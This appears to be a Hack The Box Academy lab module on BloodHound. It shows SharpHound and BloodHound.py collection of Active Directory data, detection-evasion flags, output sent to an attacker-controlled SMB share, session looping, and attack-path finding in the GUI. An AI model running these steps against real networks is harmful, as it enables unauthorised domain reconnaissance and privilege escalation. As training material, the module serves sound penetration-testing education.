It is known that SharpHound, by default, generates different `.json` files, then saves them in a `zip` file. It also generates a randomly named file with a `.bin` extension corresponding to the cache of the queries it performs. Defense teams could use these patterns to detect bloodhound. One way to try to hide these traces is by combining some of these options: 

| **Option**   | **Description**   |
| --------------|-------------------|
| `--memcache` | Keep cache in memory and don't write to disk.
| `--randomfilenames` | Generate random filenames for output, including the zip file.
| `--outputprefix`    | String to prepend to output file names.
| `--outputdirectory`   | Directory to output file too.
| `--zipfilename`  | Filename for the zip.
| `--zippassword`  | Password protects the zip with the specified password.

For example, we can use the `--outputdirectory` to target a shared folder and randomize everything. Let's start a shared folder in our PwnBox:

#### Start the shared folder with username and password
```shell
sudo impacket-smbserver share ./ -smb2support -user test -password test
Impacket v0.10.1.dev1+20220720.103933.3c6713e3 - Copyright 2022 SecureAuth Corporation

[*] Config file parsed
[*] Callback added for UUID 4B324FC8-1670-01D3-1278-5A47BF6EE188 V:3.0
[*] Callback added for UUID 6BFFD098-A112-3610-9833-46C3F87E345A V:1.0
[*] Config file parsed
[*] Config file parsed
[*] Config file parsed
```

Now let's connect to the shared folder and save SharpHound output there:

#### Connect to the shared folder with username and password
```shell
C:\htb> net use \\10.10.14.33\share /user:test test
The command completed successfully.
```

#### Running SharpHound and saving the output to a shared folder
```shell
C:\htb> C:\Tools\SharpHound.exe --memcache --outputdirectory \\10.10.14.33\share\ --zippassword HackTheBox --outputprefix HTB --randomfilenames
2023-01-11T11:31:43.4459137-06:00|INFORMATION|This version of SharpHound is compatible with the 4.2 Release of BloodHound
2023-01-11T11:31:43.5998704-06:00|INFORMATION|Resolved Collection Methods: Group, LocalAdmin, Session, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
2023-01-11T11:31:43.6311043-06:00|INFORMATION|Initializing SharpHound at 11:31 AM on 1/11/2023
2023-01-11T11:31:55.0551988-06:00|INFORMATION|Flags: Group, LocalAdmin, Session, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
2023-01-11T11:31:55.2710788-06:00|INFORMATION|Beginning LDAP search for INLANEFREIGHT.HTB
2023-01-11T11:31:55.3089182-06:00|INFORMATION|Producer has finished, closing LDAP channel
2023-01-11T11:31:55.3089182-06:00|INFORMATION|LDAP channel closed, waiting for consumers
2023-01-11T11:32:25.7331485-06:00|INFORMATION|Status: 0 objects finished (+0 0)/s -- Using 35 MB RAM
2023-01-11T11:32:41.7321172-06:00|INFORMATION|Consumers finished, closing output channel
2023-01-11T11:32:41.7633662-06:00|INFORMATION|Output channel closed, waiting for output task to complete
Closing writers
2023-01-11T11:32:52.2310202-06:00|INFORMATION|Status: 94 objects finished (+94 1.678571)/s -- Using 42 MB RAM
2023-01-11T11:32:52.2466171-06:00|INFORMATION|Enumeration finished in 00:00:56.9776773
2023-01-11T11:33:09.4855302-06:00|INFORMATION|SharpHound Enumeration Completed at 11:33 AM on 1/11/2023! Happy Graphing!
```

#### Unzipping the file
```shell
unzip ./HTB_20230111113143_5yssigbd.w3f
Archive:  ./HTB_20230111113143_5yssigbd.w3f
[./HTB_20230111113143_5yssigbd.w3f] HTB_20230111113143_hjclkslu.2in password: 
  inflating: HTB_20230111113143_hjclkslu.2in  
  inflating: HTB_20230111113143_hk3lxtz3.1ku  
  inflating: HTB_20230111113143_kghttiwp.jbq  
  inflating: HTB_20230111113143_kdg5svst.4sc  
  inflating: HTB_20230111113143_qeugxqep.lya  
  inflating: HTB_20230111113143_xsxzlxht.awa  
  inflating: HTB_20230111113143_51zkhw0e.bth
```

Now we can upload our data to BloodHound:

![BloodHound interface showing Database Info with DB Stats: Address (bolt://localhost:7687), DB User (neo4j), Sessions (0), Relationships (33), ACLs (26). Upload progress for files, all complete. Unzipping file notification displayed.](images/module-69-019.jpg)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> If we set a password to the zip file, we will need to unzip it first, but if we didn't, we could import the file as is, with the random name and extension and it will import it anyway.</p>
    </div>
</div>

## Session Loop Collection Method

When a user establishes a connection to a remote computer, it creates a session. The session information includes the username and the computer or IP from which the connection is coming. While active, the connection remains in the computer, but after the user disconnects, the session becomes idle and disappears in a few minutes. This means we have a small window of time to identify sessions and where users are active.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> In Active Directory environments, it is important to understand where users are connected because it helps us understand which computers to compromise to achieve our goals. </p>
    </div>
</div>

Let's open a command prompt in the target machine and type `net session` to identify if there are any active sessions:

#### Looking for Active Sessions
```shell
C:\htb> net session
There are no entries in the list.
```

There are no active sessions, which means that if we run SharpHound right now, it will not find any session on our computer. When we run the SharpHound default collection method, it also includes the `Session` collection method. This method performs one round of session collection from the target computers. If it finds a session during that collection, it will collect it, but if the session expires, we won't have such information. That's why SharpHound includes the option `--loop`. We have a couple of  options to use with loops in SharpHound:

| **Option**   | **Description**   |
| --------------|-------------------|
| `--Loop` | Loop computer collection.
| `--loopduration` | Duration to perform looping (Default 02:00:00).
| `--loopinterval`    | Interval to sleep between loops (Default 00:00:30).
| `--stealth` | Perform "stealth" data collection. Only touch systems are the most likely to have user session data.

If we want to search sessions for the following hour and query each computer every minute, we can use SharpHound as follow:

#### Session Loop
```shell
C:\Tools> SharpHound.exe -c Session --loop --loopduration 01:00:00 --loopinterval 00:01:00
2023-01-11T14:15:48.9375275-06:00|INFORMATION|This version of SharpHound is compatible with the 4.2 Release of BloodHound
2023-01-11T14:15:49.1382880-06:00|INFORMATION|Resolved Collection Methods: Session
2023-01-11T14:15:49.1695244-06:00|INFORMATION|Initializing SharpHound at 2:15 PM on 1/11/2023
2023-01-11T14:16:00.4571231-06:00|INFORMATION|Flags: Session
2023-01-11T14:16:00.6108583-06:00|INFORMATION|Beginning LDAP search for INLANEFREIGHT.HTB
2023-01-11T14:16:00.6421492-06:00|INFORMATION|Producer has finished, closing LDAP channel
2023-01-11T14:16:00.6421492-06:00|INFORMATION|LDAP channel closed, waiting for consumers
2023-01-11T14:16:00.7268495-06:00|INFORMATION|Consumers finished, closing output channel
2023-01-11T14:16:00.7424755-06:00|INFORMATION|Output channel closed, waiting for output task to complete
Closing writers
2023-01-11T14:16:00.9587384-06:00|INFORMATION|Status: 4 objects finished (+4 Infinity)/s -- Using 35 MB RAM
2023-01-11T14:16:00.9587384-06:00|INFORMATION|Enumeration finished in 00:00:00.3535475
2023-01-11T14:16:01.0434611-06:00|INFORMATION|Creating loop manager with methods Session
2023-01-11T14:16:01.0434611-06:00|INFORMATION|Starting looping
2023-01-11T14:16:01.0434611-06:00|INFORMATION|Waiting 30 seconds before starting loop
2023-01-11T14:16:31.0598479-06:00|INFORMATION|Looping scheduled to stop at 01/11/2023 15:16:31
2023-01-11T14:16:31.0598479-06:00|INFORMATION|01/11/2023 14:16:31 - 01/11/2023 15:16:31
2023-01-11T14:16:31.0598479-06:00|INFORMATION|Starting loop 1 at 2:16 PM on 1/11/2023
2023-01-11T14:16:31.0754340-06:00|INFORMATION|Beginning LDAP search for INLANEFREIGHT.HTB
2023-01-11T14:16:31.0754340-06:00|INFORMATION|Producer has finished, closing LDAP channel
2023-01-11T14:16:31.0754340-06:00|INFORMATION|LDAP channel closed, waiting for consumers
2023-01-11T14:16:42.1893741-06:00|INFORMATION|Consumers finished, closing output channel
2023-01-11T14:16:42.1893741-06:00|INFORMATION|Output channel closed, waiting for output task to complete
...SNIP...
```

Watch the video [How BloodHound's session collection works](https://www.youtube.com/watch?v=q86VgM2Tafc) from the SpecterOps team for a deeper explanation of this collection method. Here is another excellent [blog post from Compass Security](https://blog.compass-security.com/2022/05/bloodhound-inner-workings-part-2/) regarding session enumeration by Sven Defatsch.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> BloodHound video was recorded before Microsoft introduced the requirement to be an administrator to collect session data. </p>
    </div>
</div>

## Running from Non-Domain-Joined Systems

Sometimes we might need to run SharpHound from a computer, not a domain member, such as when conducting a Hack The Box attack or internal penetration test with only network access. 

In these scenarios, we can use `runas /netonly /user:<DOMAIN>\<username> <app>` to execute the application with specific user credentials. The `/netonly` flag ensures network access using the provided credentials. 

Let's use a computer that is not a member of the domain for this and complete the following steps:

1. Connect via RDP to the target IP and port 13389 using the following credentials: `haris:Hackthebox`.

#### Connect via RDP to the Non-Domain-Joined System
```shell
xfreerdp /v:10.129.204.207:13389 /u:haris /p:Hackthebox /dynamic-resolution /drive:.,linux                 
[12:13:14:635] [173624:173625] [INFO][com.freerdp.core] - freerdp_connect:freerdp_set_last_error_ex resetting error state
[12:13:14:635] [173624:173625] [INFO][com.freerdp.client.common.cmdline] - loading channelEx rdpdr                      
[12:13:14:635] [173624:173625] [INFO][com.freerdp.client.common.cmdline] - loading channelEx rdpsnd                 
[12:13:14:635] [173624:173625] [INFO][com.freerdp.client.common.cmdline] - loading channelEx cliprd
...SNIP...
```

Before using SharpHound, we need to be able to resolve the DNS names of the target domain, and if we have network access to the domain's DNS server, we can configure our network card DNS settings to that server. If this is not the case, we can set up our [hosts file](https://en.wikiversity.org/wiki/Hosts_file/Edit) and include the DNS names of the domain controller.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Note that even when using the DNS name in the host file, you may introduce some errors due to name resolution issues that do not exist in the file or are misconfigured.</p>
    </div>
</div>

2. Configure the DNS server to the IP `172.16.130.3` (Domain Controller Internal IP). In this exercise the DNS are already configured, there is no need to change them.

![Network Connections window showing Ethernet0 properties. IPv4 settings: IP address 172.16.130.231, Subnet mask 255.255.255.0, Preferred DNS server 172.16.130.3. Options to obtain IP and DNS automatically are unchecked.](images/module-69-020.jpg)

3. Run `cmd.exe` and execute the following command to launch another `cmd.exe` with the htb-student credentials. It will ask for a password. The password is `HTBRocks!`:

```shell
C:\htb> runas /netonly /user:INLANEFREIGHT\htb-student cmd.exe
Enter the password for INLANEFREIGHT\htb-student:
Attempting to start cmd.exe as user "INLANEFREIGHT\htb-student" ...
```

![Command Prompt window showing command to run cmd.exe as user INLANEFREIGHT\htb-student. Prompt at C:\Windows\system32> with no further input.](images/module-69-021.jpg)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> <code>runas /netonly</code> does not validate credentials, and if we use the wrong credentials, we will notice it while trying to connect through the network. </p>
    </div>
</div>

4. Execute `net view \\inlanefreight.htb\` to confirm we had successfully authenticated.

```shell
C:\htb> net view \\inlanefreight.htb\
Shared resources at \\inlanefreight.htb\

Share name  Type  Used as  Comment.

-------------------------------------------------------------------------------
NETLOGON    Disk           Logon server share
SYSVOL      Disk           Logon server share
The command completed successfully.
```

5. Run SharpHound.exe with the option `--domain`:

```shell
C:\Tools> SharpHound.exe -d inlanefreight.htb
2023-01-12T09:25:21.5040729-08:00|INFORMATION|This version of SharpHound is compatible with the 4.2 Release of BloodHound
2023-01-12T09:25:21.6603414-08:00|INFORMATION|Resolved Collection Methods: Group, LocalAdmin, Session, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
2023-01-12T09:25:21.6760332-08:00|INFORMATION|Initializing SharpHound at 9:25 AM on 1/12/2023
2023-01-12T09:25:22.0197242-08:00|INFORMATION|Flags: Group, LocalAdmin, Session, Trusts, ACL, Container, RDP, ObjectProps, DCOM, SPNTargets, PSRemote
2023-01-12T09:25:22.2541585-08:00|INFORMATION|Beginning LDAP search for INLANEFREIGHT.HTB
2023-01-12T09:25:22.3010985-08:00|INFORMATION|Producer has finished, closing LDAP channel
2023-01-12T09:25:22.3010985-08:00|INFORMATION|LDAP channel closed, waiting for consumers
2023-01-12T09:25:52.3794310-08:00|INFORMATION|Status: 0 objects finished (+0 0)/s -- Using 36 MB RAM
2023-01-12T09:26:21.3792883-08:00|INFORMATION|Consumers finished, closing output channel
2023-01-12T09:26:21.4261266-08:00|INFORMATION|Output channel closed, waiting for output task to complete
Closing writers
2023-01-12T09:26:21.4885564-08:00|INFORMATION|Status: 94 objects finished (+94 1.59322)/s -- Using 44 MB RAM
2023-01-12T09:26:21.4885564-08:00|INFORMATION|Enumeration finished in 00:00:59.2357019
2023-01-12T09:26:21.5665717-08:00|INFORMATION|Saving cache with stats: 53 ID to type mappings.
 53 name to SID mappings.
 1 machine sid mappings.
 2 sid to domain mappings.
 0 global catalog mappings.
2023-01-12T09:26:21.5822432-08:00|INFORMATION|SharpHound Enumeration Completed at 9:26 AM on 1/12/2023! Happy Graphing!
```

## Up Next 

We explore some use cases of SharpHound on Windows and how we can collect information from the domain we are attacking. 

The following section will see how we can collect information from Linux.


# BloodHound.py - Data Collection from Linux

----

[SharpHound](https://github.com/BloodHoundAD/SharpHound) does not have an official data collector tool for Linux. However, [Dirk-jan Mollema](https://twitter.com/_dirkjan) created [BloodHound.py](https://github.com/fox-it/BloodHound.py), a Python-based collector for BloodHound based on Impacket, to allow us to collect Active Directory information from Linux for BloodHound.

---- 

## Installation 

We can install [BloodHound.py](https://github.com/fox-it/BloodHound.py) with `pip install bloodhound` or by cloning its repository and running `python setup.py install`. To run, it requires `impacket`, `ldap3`, and `dnspython`. The tool can be installed via pip by typing the following command:

#### Install BloodHound.py
```shell
pip install bloodhound
Defaulting to user installation because normal site-packages is not writeable
Collecting bloodhound
  Downloading bloodhound-1.6.0-py3-none-any.whl (80 kB)
     ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 81.0/81.0 kB 1.8 MB/s eta 0:00:00
Requirement already satisfied: ldap3!=2.5.0,!=2.5.2,!=2.6,>=2.5 in /home/plaintext/.local/lib/python3.9/site-packages (from bloodhound) (2.9.1)
Requirement already satisfied: pyasn1>=0.4 in /usr/local/lib/python3.9/dist-packages (from bloodhound) (0.4.6)
Requirement already satisfied: impacket>=0.9.17 in /home/plaintext/.local/lib/python3.9/site-packages (from bloodhound) (0.10.1.dev1+20220720.103933.3c6713e3)
Requirement already satisfied: future in /usr/lib/python3/dist-packages (from bloodhound) (0.18.2)
Requirement already satisfied: dnspython in /usr/local/lib/python3.9/dist-packages (from bloodhound) (2.2.1)
Requirement already satisfied: charset-normalizer in /home/plaintext/.local/lib/python3.9/site-packages (from impacket>=0.9.17->bloodhound) (2.0.12)
Requirement already satisfied: six in /usr/local/lib/python3.9/dist-packages (from impacket>=0.9.17->bloodhound) (1.12.0)
Requirement already satisfied: pycryptodomex in /usr/lib/python3/dist-packages (from impacket>=0.9.17->bloodhound) (3.9.7)
Requirement already satisfied: ldapdomaindump>=0.9.0 in /usr/lib/python3/dist-packages (from impacket>=0.9.17->bloodhound) (0.9.3)
Requirement already satisfied: dsinternals in /home/plaintext/.local/lib/python3.9/site-packages (from impacket>=0.9.17->bloodhound) (1.2.4)
Requirement already satisfied: flask>=1.0 in /usr/lib/python3/dist-packages (from impacket>=0.9.17->bloodhound) (1.1.2)
Requirement already satisfied: pyOpenSSL>=21.0.0 in /home/plaintext/.local/lib/python3.9/site-packages (from impacket>=0.9.17->bloodhound) (22.1.0)
Requirement already satisfied: cryptography<39,>=38.0.0 in /home/plaintext/.local/lib/python3.9/site-packages (from pyOpenSSL>=21.0.0->impacket>=0.9.17->bloodhound) (38.0.3)
Requirement already satisfied: cffi>=1.12 in /usr/local/lib/python3.9/dist-packages (from cryptography<39,>=38.0.0->pyOpenSSL>=21.0.0->impacket>=0.9.17->bloodhound) (1.12.3)
Requirement already satisfied: pycparser in /usr/local/lib/python3.9/dist-packages (from cffi>=1.12->cryptography<39,>=38.0.0->pyOpenSSL>=21.0.0->impacket>=0.9.17->bloodhound) (2.19)
Installing collected packages: bloodhound
Successfully installed bloodhound-1.6.0
```

To install it from the source, we can clone the [BloodHound.py GitHub repository](https://github.com/fox-it/BloodHound.py) and run the following command:

#### Install BloodHound.py from the source
```shell
git clone https://github.com/fox-it/BloodHound.py -q
cd BloodHound.py/
sudo python3 setup.py install
running install
running bdist_egg
running egg_info
creating bloodhound.egg-info
writing bloodhound.egg-info/PKG-INFO
writing dependency_links to bloodhound.egg-info/dependency_links.txt
writing entry points to bloodhound.egg-info/entry_points.txt
writing requirements to bloodhound.egg-info/requires.txt
writing top-level names to bloodhound.egg-info/top_level.txt
writing manifest file 'bloodhound.egg-info/SOURCES.txt'
reading manifest file 'bloodhound.egg-info/SOURCES.txt'
writing manifest file 'bloodhound.egg-info/SOURCES.txt'
installing library code to build/bdist.linux-x86_64/egg
running install_lib
running build_py
creating build
creating build/lib
creating build/lib/bloodhound
copying bloodhound/__init__.py -> build/lib/bloodhound
copying bloodhound/__main__.py -> build/lib/bloodhound
...SNIP...
```

## BloodHound.py Options

We can use `--help` to list all `BloodHound.py` options. The following list corresponds to version 1.6.0:

#### BloodHound.py options
```shell
python3 bloodhound.py 
usage: bloodhound.py [-h] [-c COLLECTIONMETHOD] [-d DOMAIN] [-v] [-u USERNAME] [-p PASSWORD] [-k] [--hashes HASHES] [-no-pass] [-aesKey hex key]
                     [--auth-method {auto,ntlm,kerberos}] [-ns NAMESERVER] [--dns-tcp] [--dns-timeout DNS_TIMEOUT] [-dc HOST] [-gc HOST]
                     [-w WORKERS] [--exclude-dcs] [--disable-pooling] [--disable-autogc] [--zip] [--computerfile COMPUTERFILE]
                     [--cachefile CACHEFILE]

Python based ingestor for BloodHound
For help or reporting issues, visit https://github.com/Fox-IT/BloodHound.py

optional arguments:
  -h, --help            show this help message and exit
  -c COLLECTIONMETHOD, --collectionmethod COLLECTIONMETHOD
                        Which information to collect. Supported: Group, LocalAdmin, Session, Trusts, Default (all previous), DCOnly (no computer
                        connections), DCOM, RDP,PSRemote, LoggedOn, Container, ObjectProps, ACL, All (all except LoggedOn). You can specify more
                        than one by separating them with a comma. (default: Default)
  -d DOMAIN, --domain DOMAIN
                        Domain to query.
  -v                    Enable verbose output

authentication options:
  Specify one or more authentication options. 
  By default Kerberos authentication is used and NTLM is used as fallback. 
  Kerberos tickets are automatically requested if a password or hashes are specified.

  -u USERNAME, --username USERNAME
                        Username. Format: username[@domain]; If the domain is unspecified, the current domain is used.
  -p PASSWORD, --password PASSWORD
                        Password
  -k, --kerberos        Use kerberos
  --hashes HASHES       LM:NLTM hashes
  -no-pass              don't ask for password (useful for -k)
  -aesKey hex key       AES key to use for Kerberos Authentication (128 or 256 bits)
  --auth-method {auto,ntlm,kerberos}
                        Authentication methods. Force Kerberos or NTLM only or use auto for Kerberos with NTLM fallback

collection options:
  -ns NAMESERVER, --nameserver NAMESERVER
                        Alternative name server to use for queries
  --dns-tcp             Use TCP instead of UDP for DNS queries
  --dns-timeout DNS_TIMEOUT
                        DNS query timeout in seconds (default: 3)
  -dc HOST, --domain-controller HOST
                        Override which DC to query (hostname)
  -gc HOST, --global-catalog HOST
                        Override which GC to query (hostname)
  -w WORKERS, --workers WORKERS
                        Number of workers for computer enumeration (default: 10)
  --exclude-dcs         Skip DCs during computer enumeration
  --disable-pooling     Don't use subprocesses for ACL parsing (only for debugging purposes)
  --disable-autogc      Don't automatically select a Global Catalog (use only if it gives errors)
  --zip                 Compress the JSON output files into a zip archive
  --computerfile COMPUTERFILE
                        File containing computer FQDNs to use as allowlist for any computer based methods
  --cachefile CACHEFILE
                        Cache file (experimental)
```

As BloodHound.py uses `impacket`, options such as the use of hashes, ccachefiles, aeskeys, kerberos, among others, are also available for BloodHound.py. 

----

## Using BloodHound.py

To use BloodHound.py in Linux, we will need `--domain` and `--collectionmethod` options and the authentication method. Authentication can be a username and password, an NTLM hash, an AES key, or a ccache file. BloodHound.py will try to use the Kerberos authentication method by default, and if it fails, it will fall back to NTLM. 

Another critical piece is the domain name resolution. If our DNS server is not the domain DNS server, we can use the option `--nameserver`, which allows us to specify an alternative name server for queries.

#### Running BloodHound.py
```shell
bloodhound-python -d inlanefreight.htb -c DCOnly -u htb-student -p HTBRocks! -ns 10.129.204.207 -k                                                                    
INFO: Found AD domain: inlanefreight.htb                                                                                                                                   
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (inlanefreight.htb:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: dc01.inlanefreight.htb                 
INFO: Found 1 domains                                                                                                                                                      
INFO: Found 1 domains in the forest                                                  
INFO: Connecting to LDAP server: dc01.inlanefreight.htb                                                                                                                    
INFO: Found 6 users                  
INFO: Found 52 groups                                                                                                                                                      
INFO: Found 2 gpos                                                                   
INFO: Found 1 ous                                                                                                                                                          
INFO: Found 19 containers                                                            
INFO: Found 3 computers                                                              
INFO: Found 0 trusts                                                                 
INFO: Done in 00M 11S
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Kerberos authentication requires the host to resolve the domain FQDN. This means that the option <code>--nameserver</code> is not enough for Kerberos authentication because our host needs to resolve the DNS name KDC for Kerberos to work. If we want to use Kerberos authentication, we need to set the DNS Server to the target machine or configure the DNS entry in our hosts' file. Due to the requirements of Kerberos we must synchronize the time between the KDC and the attacker host using <code>sudo ntpdate [TARGET_IP]</code>.</p>
    </div>
</div>

Let's add the DNS entry in our hosts file: 

#### Setting up the /etc/hosts file
```shell
echo -e "\n10.129.204.207 dc01.inlanefreight.htb dc01 inlanefreight inlanefreight.htb" | sudo tee -a /etc/hosts

10.129.204.207 dc01.inlanefreight.htb dc01 inlanefreight inlanefreight.htb
```

Use BloodHound.py with Kerberos authentication: 

#### Using BloodHound.py with Kerberos authentication
```shell
bloodhound-python -d inlanefreight.htb -c DCOnly -u htb-student -p HTBRocks! -ns 10.129.204.207 --kerberos
INFO: Found AD domain: inlanefreight.htb
INFO: Getting TGT for user
INFO: Connecting to LDAP server: dc01.inlanefreight.htb
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Connecting to LDAP server: dc01.inlanefreight.htb
INFO: Found 6 users
INFO: Found 52 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 3 computers
INFO: Found 0 trusts
INFO: Done in 00M 11S
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Kerberos Authentication is the default authentication method for Windows. Using this method instead of NTLM makes our traffic look more normal.</p>
    </div>
</div>

## BloodHound.py Output files

Once the collection finishes, it will produce the JSON files, but by default, it won't zip the content as SharpHound does. If we want the content to be placed in a zip file, we need to use the option `--zip`.

#### List All Collections of BloodHound.py
```shell
ls
20230112171634_computers.json   20230112171634_domains.json  20230112171634_groups.json  20230112171634_users.json
20230112171634_containers.json  20230112171634_gpos.json     20230112171634_ous.json
```

----

## Using the Data

Now that we have seen various ways to ingest data for the `INLANEFREIGHT.HTB` domain and import it into the `BloodHound` GUI let's analyze the results and look for some common issues.


# Navigating the BloodHound GUI

The BloodHound GUI is the primary location for analyzing the data we collected using SharpHound. It has a user-friendly interface to access the data we need quickly.

We will explore BloodHound graphical interface and see how we can take advantage of it. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> See <a href="https://bloodhound.specterops.io/home">BloodHound Official Documentation</a> page for more information.</p>
    </div>
</div>

---- 

## Getting Access to BloodHound Interface

In the section [BloodHound Setup and Installation](https://academy.hackthebox.com/module/69/section/2073), we discuss connecting to BloodHound GUI. We need to ensure the neo4j database is running, execute the BloodHound application, and log in with the username and password we defined. 

When we log in successfully, BloodHound will perform the query: `Find all Domain Admins` and display the users that belong to the group. 

![BloodHound interface showing a graph of user relationships. PETER@INLANEFREIGHT.HTB is a member of ITSECURITY@INLANEFREIGHT.HTB. Other users like DAVID@INLANEFREIGHT.HTB and JULIO@INLANEFREIGHT.HTB are members of DOMAIN ADMINS@INLANEFREIGHT.HTB.](images/module-69-030.jpg)

This area is known as the `Graph Drawing Area`, where BloodHound displays nodes and their relationship using edges. We can interact with the graph, move objects, zoom in or zoom out (with the mouse scroll or the bottom right buttons), click on nodes to see more information, or right-click them to perform different actions.

![GIF showcasing the interaction with objects.](images/module-69-029.gif)

Let's describe those options:

| **Command**   | **Description**   |
| --------------|-------------------|
| Set as Starting Node | Set this node as the starting point in the pathfinding tool. Click this, and we will see this node’s name in the search bar. Then, we can select another node to target after clicking the pathfinding button. |
|Set as Ending Node | Set this node as the target node in the pathfinding tool.|
|Shortest Paths to Here | This will perform a query to find all shortest paths from any arbitrary node in the database to this node. This may cause a long query time in neo4j and an even longer render time in the BloodHound GUI. |
| Shortest Paths to Here from Owned | Find attack paths to this node from any node you have marked as owned. |
| Edit Node | This brings up the node editing modal, where you can edit current properties on the node or even add our custom properties to the node. |
| Mark Group as Owned | This will internally set the node as owned in the neo4j database, which you can then use in conjunction with other queries such as “Shortest paths to here from Owned”. |
| Mark/Unmark Group as High Value | Some nodes are marked as “high value” by default, such as the domain admins group and enterprise admin group. We can use this with other queries, such as “shortest paths to high-value assets”. |
| Delete Node | Deletes the node from the neo4j database. |

The `Graph Drawing Area` lets us also interact with `Edges`. They represent the link between two nodes and help us understand how we will move from one object to another. As BloodHound has many edges it's challenging to keep track of how we can abuse every single one. The BloodHound team included a `help menu` under edges, where we can see information, examples, and references on how to abuse every single edge. 

![GIF showcasing the shortest path to the Domain Admins group.](images/module-69-028.gif)


## Search Bar

The search bar is one of the elements of BloodHound that we will use the most. We can search for specific objects by their name or type. If we click on a node we searched, its information will be displayed in the node info tab. 

If we want to search for a specific type, we can prepend our search with node type, for example, `user:peter` or `group:domain`. Let's see this in action:

![GIF showcasing the search bar.](images/module-69-027.gif)

Here's the complete list of node types we can prepend to our search:

Active Directory
* Group
* Domain
* Computer
* User
* OU
* GPO
* Container

Azure
* AZApp
* AZRole
* AZDevice
* AZGroup
* AZKeyVault
* AZManagementGroup
* AZResourceGroup
* AZServicePrincipal
* AZSubscription
* AZTenant
* AZUser
* AZVM

## Pathfinding

Another great feature in the search bar is `Pathfinding`. We can use it to find an attack path between two given nodes. 

For example, we can look for an attack path from `ryan` to `Domain Admins`. The path result is:

`Ryan > Mark > HelpDesk > ITSecurity > Domain Admins`

This path contains the edge `ForceChangePassword`; let's say we want to avoid changing users' passwords. We can use the filter option, uncheck `ForceChangePassword`, and search for the path without this edge. The result is: 

`Ryan > AddSelf > Tech_Support > Testinggroup > HelpDesk > ITSecurity > Domain Admins`

![GIF showcasing the setting of a Start node and Target node.](images/module-69-026.gif)

## Upper Right Menu

We will find various options to interact with in the top right corner. Let's explain some of these options:

![GIF showcasing the upper right menu and the various options.](images/module-69-025.gif)

* `Refresh`: reruns the previous query and shows the results

* `Export Graph`: Saves the current graph in JSON format so it can be imported later. We can also save the current graph as a picture in PNG format.

* `Import Graph`: We can display the JSON formatted graph we exported.

![GIF showcasing the Export Graph functionality.](images/module-69-024.gif)

* `Upload Data`: Uploads SharpHound, BloodHound.py, or AzureHound data to Neo4j. We can select the upload data with the upload button or drag and drop the JSON or zip file directly into the BloodHound window.

![GIF showcasing the Upload functionality.](images/module-69-023.gif)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> When we upload, BloodHound will add any new data but ignore any duplicated data.</p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Zip files cannot be password protected from being uploaded.</p>
    </div>
</div>

* `Change Layout Type`: Changes between hierarchical or force-directed layouts. 

* `Settings`: Allows us to adjust the display settings for nodes and edges, enabling query to debug mode, low detail mode, and dark mode.
    * `Node Collapse Threshold`: Collapse nodes at the end of paths that only have one relationship. 0 to Disable, Default 5.
    * `Edge Label Display`: When to display edge labels. If Always Display, edges such as MemberOf, Contains, etc., will always be said.
    * `Node Label Display`: When to display node labels. If Always Display, node names, user names, computer names, etc., will always be displayed.
    * `Query Debug Mode`: Raw queries will appear in Raw Query Box. We will discuss more on this in the [Cypher Queries](https://academy.hackthebox.com/module/69/section/2081) section.
    * `Low Detail Mode`: Graphic adjustments to improve performance. 
    * `Dark Mode`: Enable Dark mode for the interface.

![Settings window with options: Node Collapse Threshold set to 5, Edge and Node Label Display set to "Always Display." Query Debug Mode and Low Detail Mode are unchecked. Dark Mode is checked.](images/module-69-022.jpg)

* `About`: Shows information about the author and version of the software.

## Shortcuts

There are four (4) shortcuts that we can take advantage from:

| **Shortcut**   | **Description**   |
| --------------|-------------------|
|`CTRL` | Pressing CTRL will cycle through the three different node label display settings - default, always show, always hide. |
| `Spacebar` | Pressing the spacebar will bring up the spotlight window, which lists all currently drawn nodes. Click an item in the list, and the GUI will zoom into and briefly highlight that node. |
| `Backspace` | Pressing backspace will return to the previous graph result rendering. This is the same functionality as clicking the Back button in the search bar. |
| `S` | Pressing the letter s will toggle the expansion or collapse of the information panel below the search bar. This is the same functionality as clicking the More Info button in the search bar. |

## Database Info

The BloodHound Database Info tab gives users a quick overview of their current BloodHound database status. Here, users can view the database's number of sessions, relationships, ACLs, Azure objects and relationships, and Active Directory Objects.

Additionally, there are several options available for managing the database.:

| **Option**   | **Description**   |
| --------------|-------------------|
|`Clear Database` | Lets users completely clear the database of all nodes, relationships, and properties. This can be useful when starting a new assessment or dealing with outdated data. |
| `Clear Sessions` | Lets users clear all saved sessions from the database. |
| `Refresh Database Stats` | Updates the displayed statistics to reflect any changes made to the database. |
| `Warming Up Database` |  Is a process that puts the entire database into memory, which can significantly speed up queries. However, this process can take some time to complete, especially if the database is large. |

## Next Section

In this section, we learned how to use BloodHound's graphical interface and its most useful features. In the next section we will see in detail the different BloodHound nodes for Active Directory.


# Nodes

Nodes are the objects we interact with using BloodHound. These represent Active Directory and Azure objects. However, this section will only focus on Active Directory objects. 

When we run SharpHound, it collects specific information from each node based on its type. The nodes that we will find in BloodHound according to version 4.2 are:
| **Node** | **Description** |
| ----- | ----- |
| [Users](https://bloodhound.specterops.io/resources/nodes/user) | Objects that represent individuals who can log in to a network and access resources. Each user has a unique username and password that allows them to authenticate and access resources such as files, folders, and printers. |
